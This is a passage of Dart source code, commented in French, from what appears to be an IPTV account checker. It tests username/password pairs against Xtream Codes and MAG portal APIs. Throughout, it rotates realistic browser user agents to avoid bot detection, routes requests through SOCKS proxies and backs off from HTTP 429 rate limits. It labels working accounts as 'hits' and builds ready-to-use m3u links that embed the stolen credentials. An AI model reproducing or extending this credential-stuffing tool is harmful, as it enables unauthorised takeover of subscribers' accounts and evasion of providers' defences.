          final hsUrl = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
          final (body, st) = await _getWithCurl(
              hsUrl, _getMagHeaders(ep, serv, _magUa, mac, ids['adid']!, ''),
              proxy: null);
          if (st == 200 && body != null) {
            final tk = _extractTokenFromBody(body);
            if (tk != null) { freshToken = tk; freshHost = ep; break; }
          }
        }
        if (freshToken != null && freshToken.isNotEmpty) {
          final freshHeaders = _getMagHeaders(freshHost, serv, _magUa, mac, ids['adid']!, freshToken);
          final lk2 = await _curlRetry(
              '$freshHost?type=$linkType&action=create_link&cmd=$cmdEnc$epParam&JsHttpRequest=1-xml',
              freshHeaders);
          if (lk2 != null) {
            try {
              final js2 = (jsonDecode(lk2) is Map) ? jsonDecode(lk2)['js'] : null;
              final c2 = js2 is Map ? (js2['cmd']?.toString() ?? '') : '';
              streamUrl = _parseMagCmd(c2);
            } catch (_) {}
          }
        }
      } catch (_) {}
    }

    return _isRealUrl(streamUrl) ? streamUrl : null;
  }

  /// Formate une liste de noms de catégories en ligne lisible (façon Red_Bleu).
  /// Strip les préfixes décoratifs (ⓘ, ║, |, ★ …), déduplique, et tronque à 20.
  String _fmtCategoriesLine(List<String> names, {int max = 20}) {
    if (names.isEmpty) return '';
    final cleaned = names
        .map((n) => n.replaceAll(RegExp(r'^[ⓘ║|✦★•>\s▶➤◆◉⚡]+'), '').replaceAll(RegExp(r'[\s║|•▶◆]+$'), '').trim())
        .where((n) => n.isNotEmpty)
        .toSet()
        .toList();
    if (cleaned.length <= max) return cleaned.join(', ');
    return '${cleaned.take(max).join(', ')} (+${cleaned.length - max})';
  }

  /// Suit les redirections HTTP manuellement et retourne la chaîne de codes.
  /// Ex. : "301→302→200". Sans redirection : "200".
  Future<String> _detectRedirectChain(Dio dio, String url, Map<String, String> headers) async {
    final codes = <int>[];
    var current = url;
    for (var hop = 0; hop < 6; hop++) {
      try {
        final r = await dio.get(current, options: Options(
          headers: headers, followRedirects: false,
          validateStatus: (s) => s != null,
          receiveTimeout: const Duration(seconds: 6),
          sendTimeout: const Duration(seconds: 6),
        ));
        final code = r.statusCode ?? 0;
        codes.add(code);
        if (code >= 300 && code < 400) {
          final loc = r.headers.value('location') ?? '';
          if (loc.isEmpty) break;
          current = loc.startsWith('http') ? loc : Uri.parse(current).resolve(loc).toString();
        } else {
          break;
        }
      } catch (_) { break; }
    }
    return codes.isEmpty ? '' : codes.join('→');
  }

  (String, String) _parseXtreamExpiry(dynamic expVal) {
    final raw = (expVal ?? '').toString().trim();
    if (raw.isEmpty || _nullDates.contains(raw)) return ('Unlimited', '9999');
    final ts = int.tryParse(raw);
    if (ts != null && ts > 1000000000) {
      final dt = DateTime.fromMillisecondsSinceEpoch(ts * 1000);
      final days = dt.difference(DateTime.now()).inDays;
      return ('${dt.day}/${dt.month}/${dt.year}', '$days');
    }
    final dt = _parseExpiryDate(raw);
    if (dt != null) {
      final days = dt.difference(DateTime.now()).inDays;
      return ('${dt.day}/${dt.month}/${dt.year}', '$days');
    }
    return (raw, '?');
  }

  /// Détecte si le proxy est SOCKS (Dio ne les supporte pas nativement → curl).
  bool _isSocksProxy(Map<String, String>? proxy) {
    if (proxy == null) return false;
    final raw = proxy['http'] ?? '';
    return raw.startsWith('socks4://') || raw.startsWith('socks5://');
  }

  /// GET via curl pour Xtream quand le proxy est SOCKS (Dio ne gère pas SOCKS).
  /// Retourne un Response Dio synthétique pour rester compatible avec le code existant.
  Future<Response?> _curlGetAsResponse(String url, Map<String, String> headers, {int baseTimeout = 10, Map<String, String>? proxy}) async {
    final (body, statusCode) = await _getWithCurl(url, headers, baseTimeout: baseTimeout, proxy: proxy);
    if (body == null && statusCode == null) return null;
    return Response(
      requestOptions: RequestOptions(path: url),
      statusCode: statusCode ?? 0,
      data: body ?? '',
    );
  }

  Future<Response?> _tryXtreamEndpoints(Dio dio, String base, String user, String pass, Map<String, String> headers, int timeoutSec, {bool hasProxy = false, Map<String, String>? proxy}) async {
    final u = Uri.encodeComponent(user);
    final p = Uri.encodeComponent(pass);
    final eps = [
      '$base/player_api.php?username=$u&password=$p',
      '$base/panel_api.php?username=$u&password=$p',
      '$base/api/player_api.php?username=$u&password=$p',
    ];

    final useSocks = _isSocksProxy(proxy);

    // Teste les 3 endpoints EN PARALLÈLE (1 tentative chacun).
    final results = await Future.wait(
      eps.map((ep) => useSocks
          ? _curlGetAsResponse(ep, headers, baseTimeout: timeoutSec, proxy: proxy)
          : _getWithRetry(dio, ep, headers, baseTimeout: timeoutSec, maxTry: 1, hasProxy: hasProxy)),
    );

    bool any429 = false;
    for (final r in results) {
      if (r == null) continue;
      if (r.statusCode == 429) {
        if (!hasProxy) _note429(base);
        any429 = true;
        continue;
      }
      final sc = r.statusCode ?? 0;
      if (sc > 0 && sc < 600) {
        final raw = r.data.toString();
        final brace = raw.indexOf('{');
        final bracket = raw.indexOf('[');
        final start = (brace >= 0 && (bracket < 0 || brace < bracket)) ? brace : bracket;
        if (start >= 0) {
          try {
            if (jsonDecode(raw.substring(start)) is Map) {
              if (!hasProxy) _resetCooldown(base);
              return r;
            }
          } catch (_) {}
        }
      }
    }
    if (any429 && results.every((r) => r == null || r.statusCode == 429)) {
      return Response(
        requestOptions: RequestOptions(path: base),
        statusCode: 429,
        data: '{"rate_limit":true}',
      );
    }
    return null;
  }

  Future<Map<String, dynamic>> _checkXtream(String server, String user, String pass, Map<String, String>? proxy) async {
    final dio = _getDio(proxy);
    var base = server.trimRight().replaceAll(RegExp(r'/+$'), '');
    if (base.endsWith('/c')) {
      base = base.substring(0, base.length - 2);
    }
    if (!base.startsWith('http')) base = 'http://$base';

    final ua = _randomUa(_xtreamUserAgents);
    // Headers navigateur réalistes — un simple Accept: */* trahit un bot
    final headers = {
      'User-Agent': ua,
      'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,application/json,*/*;q=0.8',
      'Accept-Language': 'en-US,en;q=0.9,fr;q=0.8',
      'Accept-Encoding': 'gzip, deflate',
      'Connection': 'keep-alive',
    };

    final hp = proxy != null;

    // Cooldown adaptatif : attend si ce serveur a renvoyé 429 récemment
    if (!hp) await _waitCooldown(base);

    final resp = await _tryXtreamEndpoints(dio, base, user, pass, headers, hp ? max(networkTimeoutSec, 20) : networkTimeoutSec, hasProxy: hp, proxy: proxy);
    if (resp == null) {
      return {'valid': false, 'reason': 'Serveur injoignable ou réponse non reconnue', 'responseCode': 'FAIL'};
    }
    if (resp.statusCode == 429) {
      return {'valid': false, 'reason': 'Rate-limit (HTTP 429 — tous endpoints)', 'responseCode': 'BAN_IP'};
    }

    dynamic data;
    try {
      final raw = resp.data.toString();
      final brace = raw.indexOf('{');
      final bracket = raw.indexOf('[');
      final start = (brace >= 0 && (bracket < 0 || brace < bracket)) ? brace : bracket;
      data = start >= 0 ? jsonDecode(raw.substring(start)) : jsonDecode(raw);
    } catch (_) {
      return {'valid': false, 'reason': 'Reponse non-JSON', 'responseCode': 'FAIL'};
    }

    if (data is! Map) {
      return {'valid': false, 'reason': 'user_info vide', 'responseCode': 'FAIL'};
    }
    var ui = data['user_info'];
    if (ui == null) {
      if (data.containsKey('auth') || data.containsKey('username') || data.containsKey('status')) {
        ui = data;
      } else {
        return {'valid': false, 'reason': 'user_info vide', 'responseCode': 'FAIL'};
      }
    }

    if ('${ui['auth']}' == '0' || ui['status'] == 'Disabled' || ui['status'] == 'Banned' || '${ui['status']}'.toLowerCase() == 'banned' || '${ui['status']}'.toLowerCase() == 'disabled') {
      return {'valid': false, 'reason': 'Compte banni/désactivé', 'responseCode': 'FAIL'};
    }

    final (expires, days) = _parseXtreamExpiry(ui['exp_date']);
    if (days != '9999' && days != '?') {
      final d = int.tryParse(days);
      if (d != null && d < 0) {
        return {'valid': false, 'reason': 'expire', 'responseCode': 'FAIL'};
      }
    }

    int live = 0, vod = 0, series = 0;
    List<String> liveNames = [], vodNames = [], seriesNames = [];

    // Récupère les catégories d'un type donné en testant player_api puis panel_api.
    // SOCKS → curl (Dio ne gère pas SOCKS nativement).
    final _useSocks = _isSocksProxy(proxy);
    Future<(int, List<String>)> _fetchXtreamCats(String act) async {
      final u = Uri.encodeComponent(user);
      final p = Uri.encodeComponent(pass);
      for (final url in [
        '$base/player_api.php?username=$u&password=$p&action=$act',
        '$base/panel_api.php?username=$u&password=$p&action=$act',
      ]) {
        try {
          final Response? r;
          if (_useSocks) {
            r = await _curlGetAsResponse(url, headers, baseTimeout: hp ? 18 : 6, proxy: proxy);
          } else {
            r = await _getWithRetry(dio, url, headers, baseTimeout: hp ? 18 : 6, maxTry: 2, hasProxy: hp);
          }
          if (r == null) continue;
          if (r.statusCode == 200 || r.statusCode == 512) {
            dynamic cats;
            try { cats = r.data is List ? r.data : jsonDecode(r.data.toString()); } catch (_) {}
            if (cats is List && cats.isNotEmpty) {
              final names = cats
                  .where((c) => c is Map && c['category_name'] != null)
                  .map((c) => c['category_name'].toString())
                  .toList();
              return (cats.length, names);
            }
          }
        } catch (_) {}
      }
      return (0, <String>[]);
    }

    // Les 3 types en parallèle : temps total = max(live, vod, series) au lieu de leur somme.
    final catResults = await Future.wait([
      _fetchXtreamCats('get_live_categories'),
      _fetchXtreamCats('get_vod_categories'),
      _fetchXtreamCats('get_series_categories'),
    ]);
    (live, liveNames) = catResults[0];
    (vod, vodNames) = catResults[1];
    (series, seriesNames) = catResults[2];

    String hitType = 'EMPTY';
    if ('${ui['is_trial']}' == '1') {
      hitType = 'TRIAL';
    } else if (live > 0 && vod > 0 && series > 0) {
      hitType = 'FULL';
    } else if (live > 0) {
      hitType = 'LIVE';
    } else if (vod > 0) {
      hitType = 'VOD';
    } else if (series > 0) {
      hitType = 'SERIES';
    }

    if (hitType == 'EMPTY') {
      // Si user_info est valide (auth OK, pas banni, pas expiré) mais que les
      // catégories retournent 0, on reporte HIT_AUTH : le compte existe,
      // les catégories étaient indisponibles au moment du scan (serveur lent/T/O).
      hitType = 'HIT_AUTH';
    }

    final country = proxy != null ? _countryFromTld(base) : await getCountryFromServer(base);

    // Chaîne de redirections (best-effort, non bloquante)
    String httpChain = '';
    try {
      final chainDio = _getDio(proxy);
      final u = Uri.encodeComponent(user);
      final p = Uri.encodeComponent(pass);
      httpChain = await _detectRedirectChain(chainDio, '$base/player_api.php?username=$u&password=$p', {'User-Agent': ua});
    } catch (_) {}

    // Lignes formatées des catégories (façon Red_Bleu _fmt_categories_line)
    final liveCatsLine = _fmtCategoriesLine(liveNames);
    final vodCatsLine = _fmtCategoriesLine(vodNames);
    final seriesCatsLine = _fmtCategoriesLine(seriesNames);

    return {
      'valid': true, 'type': 'xtream', 'user': user, 'pass': pass, 'host': base,
      'exp': expires, 'days': days, 'live': live, 'vod': vod, 'series': series,
      'live_cats': liveNames, 'vod_cats': vodNames, 'series_cats': seriesNames,
      'live_cats_line': liveCatsLine, 'vod_cats_line': vodCatsLine, 'series_cats_line': seriesCatsLine,
      'hit_type': hitType, 'max_conn': ui['max_connections'] ?? '1', 'responseCode': '200',
      'm3u': '$base/get.php?username=$user&password=$pass&type=m3u_plus',
      'country': country, 'http_chain': httpChain,
      'proxy_used': proxy?['http'] ?? '',
    };
  }

  Future<Map<String, dynamic>> _checkM3U(String server, String user, String pass, Map<String, String>? proxy) async {
    final dio = _getDio(proxy);
    var base = server.trimRight().replaceAll(RegExp(r'/+$'), '');
    if (base.endsWith('/c')) {
      base = base.substring(0, base.length - 2);
    }
    if (!base.startsWith('http')) base = 'http://$base';

    final url = '$base/get.php?username=${Uri.encodeComponent(user)}&password=${Uri.encodeComponent(pass)}&type=m3u_plus';
    final headers = {'User-Agent': _randomUa(_xtreamUserAgents)};

    final response = await _getWithRetry(dio, url, headers, baseTimeout: 10, hasProxy: proxy != null);
    if (response == null) {
      return {'valid': false, 'responseCode': 'Timeout'};
    }
    if (response.statusCode == 200 && response.data.toString().contains('#EXTM3U')) {
      return {'valid': true, 'type': 'm3u', 'user': user, 'pass': pass, 'host': base, 'exp': 'N/A', 'live': 0, 'vod': 0, 'series': 0, 'responseCode': '200', 'proxy_used': proxy?['http'] ?? ''};
    }
    return {'valid': false, 'responseCode': '${response.statusCode}'};
  }
}
